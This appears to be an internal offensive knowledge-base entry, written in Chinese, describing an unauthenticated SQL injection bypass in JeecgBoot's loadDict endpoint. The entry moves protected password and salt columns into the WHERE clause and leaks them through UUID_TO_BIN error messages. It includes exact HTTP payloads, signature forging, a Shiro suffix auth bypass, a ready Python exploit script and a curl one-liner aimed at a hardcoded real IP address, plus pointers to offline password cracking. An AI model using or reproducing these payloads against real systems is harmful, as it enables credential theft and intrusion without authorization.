# JeecgBoot loadDict：敏感字段规则只查 select 段 → WHERE 段 + 单参函数报错回显

> 本条只讲**绕过「敏感表和敏感字段禁止查询」的新路径**。原语本身（.js/.pdf 后缀绕 Shiro、X-Sign 盐离线复算、第 4 段直拼 WHERE）见
> kb `jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀`（id=18651）；
> 同靶标逐位布尔盲取同一列见 kb `jeecgboot-loaddict-条件段布尔盲注-...-用-length-h`（id=39795，约 60 发/列）；
> 敏感规则按「表名+字段名」配置、业务表同名列不受保护见 kb 34628；口令离线还原同见 34628。

## 0. 结论先行

「敏感表和敏感字段禁止查询」这条安全规则的校验对象只有 **dictCode 的 text/value 段（即 SELECT 列）**，
第 4 段 WHERE 条件里引用 `password` / `salt` 不受该规则约束。

于是把敏感列放进 WHERE，再套一个**单参函数**让它对非预期类型抛 MySQL 异常，
MyBatis 把 `java.sql.SQLException` 文案整段塞进 `message` 返回 —— 字段值原样出现在异常串里。
一发一个字段，不需要逐位二分；异常里还附带 `jar` 部署路径与 mapper 类名。

适用范围：任何被敏感规则保护的 (表, 敏感列) —— `sys_user.password/salt`、`sys_data_source.db_password`、
第三方 `ak/sk` 等，只要能在该表的 WHERE 里被引用（同表、当前 schema、纯标识符）。

## 1. 前置与指纹

- JeecgBoot 3.x / Pro 3.9.x，API 前缀 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取，别猜 `/jeecg-boot`）。
- Shiro 静态后缀 anon 生效：`GET /jeecgboot/sys/user/list` → 401/93B「token为空!」；同路径加 `.js` → 200 业务文案。
- 后端 MySQL **8.0+**（有 `UUID_TO_BIN`）。5.7 无此函数，返回 `Unknown function`，改走布尔盲取（kb 39795）。
- 签名盐取自匿名可读的 `/js/signMd5Utils-<buildhash>.js`，全实例一致；**同一实例换版本要重取**。
- 零 Cookie / 零 Token / 零验证码。

## 2. 签名规则（复算，不能省）

```
sign = MD5( JSON(sort_keys=True, separators=(",",":"))(
            merge( parseQuery(url), {"x-path-variable": <dictCode 原串>}, body )
        ) + SALT ).upper()
```

- dictCode 是**未编码原串**（服务器按解码后的路径变量入签名），所以发请求时要 `curl -g --path-as-is` 或等价方式，别让客户端二次编码。
- 带 `?pageSize=100` 时 `pageSize` 要并进签名字典（键排序后 pageSize 在 x-path-variable 之前）。
- 头：`X-Sign`、`X-TIMESTAMP`（13 位毫秒）、`X-Version: v3`。
- 签错统一回 `code:500「Sign签名校验失败，请求参数不完整！」`——看到这句先查签名，不是漏洞不存在。

## 3. 三步判据（照抄即可）

### ① 阴性对照：规则确实拦 select 段

```http
GET /jeecgboot/sys/dict/loadDict/sys_user,username,password,1=1 ORDER BY @x.pdf?pageSize=100 HTTP/1.1
```

```json
{"code":500,"message":"系统设置了安全规则，敏感表和敏感字段禁止查询"}
```

出现这句**不是失败**，是判据：规则开着，且拦的是 select 列。

### ② 同表同列移入第 4 段 + 单参函数报错回显

```http
GET /jeecgboot/sys/dict/loadDict/sys_user,id,id,username='admin'&&UUID_TO_BIN(password)&&(@x.pdf:=1)&&@x.pdf HTTP/1.1
```

```json
{"code":500,"message":"操作失败：### Error querying database. Cause: java.sql.SQLException: Incorrect string value: '<口令哈希 hex>' for function uuid_to_bin... /usr/local/<product>/...jar"}
```

- `id,id` 作为 text/value 段：两列都不是敏感列，规则与白名单都放行。
- `@x.pdf` 同时充当 anon 后缀（路径以 `.pdf` 结尾）与条件占位；`(@x.pdf:=1)&&@x.pdf` 只为凑合法条件形态。
- `UUID_TO_BIN` 期望 36 字符 UUID 串，任何其它字符串（16/32/48 hex 的口令密文、8 字符盐）都会抛 1367，值被原样带进异常文案。
- 若回显值不是目标行（无法保证 MySQL 的求值顺序），把 WHERE 收窄到主键，如 `id=0xe9ca...` 的 hex 形式（无逗号）。

### ③ salt 同法 / 回调校验

```http
GET .../loadDict/sys_user,id,id,username='admin'&&UUID_TO_BIN(salt)&&(@x.pdf:=1)&&@x.pdf
→ code:500 "Incorrect string value: '<salt 明文>' for function uuid_to_bin"

GET .../loadDict/sys_user,username,id,username='admin'&&password='<上一步回显>'&&salt='<上一步回显>'&&(@x.pdf:=1)&&@x.pdf
→ {"code":0,"result":[{"text":"admin","value":"<admin id>"}]}
```

第三步是**必须做的证伪/证实**：能按这两列精确命中 admin 行，才说明回显的确实是真实 password/salt（而不是别的行或截断值）。

## 4. 可复用脚本

```python
#!/usr/bin/env python3
# JeecgBoot loadDict：WHERE 段引用敏感列 + 单参函数报错回显
# 仅只读 GET；不要用于批量导出全表
import hashlib, json, re, time, http.client, urllib.parse

HOST   = "121.43.52.210"      # 目标 IP / 域名（有系统代理时不要在 requests 里用 env proxy）
PORT   = 80
PREFIX = "/jeecgboot"
SALT   = "<从 /js/signMd5Utils-<buildhash>.js 取的盐>"
UA     = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def xs(dc, query=None):
    d = {"x-path-variable": dc}
    if query:
        d.update(query)
    s = json.dumps(d, separators=(",", ":"), sort_keys=True) + SALT
    return hashlib.md5(s.encode()).hexdigest().upper()

def call(dc, query=None, timeout=45):
    path = PREFIX + "/sys/dict/loadDict/" + dc          # 与原串一致，不额外 quote
    if query:
        path += "?" + urllib.parse.urlencode(query)
    c = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    c.request("GET", path, headers={
        "X-Sign": xs(dc, query),
        "X-TIMESTAMP": str(int(time.time() * 1000)),
        "X-Version": "v3",
        "User-Agent": UA,
        "Connection": "close",
    })
    r = c.getresponse(); body = r.read().decode("utf-8", "replace"); c.close()
    return r.status, body

ECHO = re.compile(r"Incorrect string value: '([^']*)'")

def echo_col(table, textcol, valcol, cond_suffix, col):
    """把 col 放进 WHERE，用 UUID_TO_BIN 触发报错回显其值"""
    dc = f"{table},{textcol},{valcol},{cond_suffix}&&UUID_TO_BIN({col})&&(@x.pdf:=1)&&@x.pdf"
    st, body = call(dc)
    m = ECHO.search(body)
    print(f"[{col}] HTTP {st} -> {m.group(1) if m else '未回显: ' + body[:180]}")

if __name__ == "__main__":
    # ① 阴性对照
    st, b = call("sys_user,username,password,1=1 ORDER BY @x.pdf", {"pageSize": "100"})
    print("[rule]", st, b[:160])
    # ② 口令哈希 / 盐
    echo_col("sys_user", "id", "id", "username='admin'", "password")
    echo_col("sys_user", "id", "id", "username='admin'", "salt")
    # ③ 同法可打任意表任意敏感列：
    #    echo_col("sys_data_source", "name", "id", "1=1", "db_password")
```

curl 等价（注意 `-g --path-as-is`，否则 `'`、`&&`、`@` 会被改写）：

```bash
H='http://121.43.52.210'; P='/jeecgboot'; SALT='<salt>'
DC="sys_user,id,id,username='admin'&&UUID_TO_BIN(password)&&(@x.pdf:=1)&&@x.pdf"
SIGN=$(DC="$DC" SALT="$SALT" python3 -c 'import hashlib,json,os;print(hashlib.md5((json.dumps({"x-path-variable":os.environ["DC"]},separators=(",",":"),sort_keys=True)+os.environ["SALT"]).encode()).hexdigest().upper())')
curl -sS -g --path-as-is --noproxy '*' "$H$P/sys/dict/loadDict/$DC" \
  -H "X-Sign: $SIGN" -H "X-TIMESTAMP: $(date +%s%3N)" -H 'X-Version: v3'
```

## 5. 判据速查表

| 回显 | 含义 | 下一步 |
|---|---|---|
| `code:0` + 有行 | 该列无过滤，可直接读 | 换成正式三列读法 |
| `系统设置了安全规则，敏感表和敏感字段禁止查询` | 规则命中 **select 段** | 把该列挪进第 4 段（本条做法） |
| `Incorrect string value: '<值>' for function uuid_to_bin` | **成功**，`<值>` 即列内容 | 做回调校验 |
| `白名单校验未通过` | (表,text,value) 三元组不在白名单 | 换 `1=1 ORDER BY @x.pdf` 形态 |
| `字典Code格式不正确` | 第 4 段出现逗号被切成 5 段 | 只用单参函数 |
| `参数存在SQL注入风险` | 命中 AND/SELECT/@@/VERSION() 关键字黑名单 | 改写条件形态 |
| `请注意，值可能存在SQL注入风险!` | 值过滤器（load_file 等） | 本条不用文件函数，无需处理 |
| `Sign签名校验失败，请求参数不完整！` | 签名算错/未并入 pageSize | 逐字对齐 dictCode 与查询参数 |
| `Unknown function 'UUID_TO_BIN'` | MySQL < 8.0 | 改布尔盲取（kb 39795） |
| 401 / 93B `token为空!` | 路径末尾没有 anon 后缀 | 用 `@x.pdf` / `.js` 收尾 |

## 6. 常见失败原因

1. **在第 4 段写了多参函数**（如 `IF(a,b,c)`、`SUBSTR(x,1,2)`）→ 逗号把 dictCode 切成 5 段，直接格式错误；本条只能用单参函数。
2. **列值为 NULL** → `UUID_TO_BIN(NULL)` 返回 NULL，不报错、无回显；先用 `&&列名 IS NOT NULL` 判，或换行。
3. **回显的不是目标行**（WHERE 求值顺序不定）→ 用主键 hex 收窄：`id=0x<32hex>`。
4. **签名与发出路径不一致**：用了 `urllib.parse.quote` 或 curl 未加 `-g --path-as-is`，`'`→`%27`、`@` 被改写，签名对不上。
5. **系统代理**：本机挂 TUN/Clash 时 200 可能是代理页；curl 加 `--noproxy '*'`，python 用 `trust_env=False`。
6. **以为阴性对照是失败**：`敏感表和敏感字段禁止查询` 恰恰证明规则开着且只覆盖 select 段，是本条的前提。
7. **把回显值当明文口令**：它是 PBEWithMD5AndDES 密文（明文=用户名、key=口令、1000 轮），需要按 kb 34628 的脚本离线求 preimage；且 hex 长度恒为 `16*ceil((len(username)+1)/8)`，长度不符说明该列不是这套算法。

## 7. 影响与定级口径

- 能力：零凭据、单发、可重复地读出被安全规则显式保护的敏感列（超管口令哈希 + 盐、数据源口令、第三方密钥），并附带部署路径与 mapper 名。
- 本次实例：读出 `sys_user` 超管 `admin` 的 password/salt 并回调校验成立 → 读档 + 凭据材料泄露 = High；
  若哈希可离线还原并登入后台，则升 Critical（还原链见 kb 34628，登录验活见 `/jeecgboot/sys/mLogin`）。
- 报告口径：写「安全规则可被绕过，敏感字段（口令哈希/盐/数据源代码口令）非预期读取」，不要写「全站明文口令泄露」。
- 红线：明文口令与哈希原值不入报告正文（可用 `<REDACTED>` + 长度/形态描述）；只读验证，不导出全表、不写库。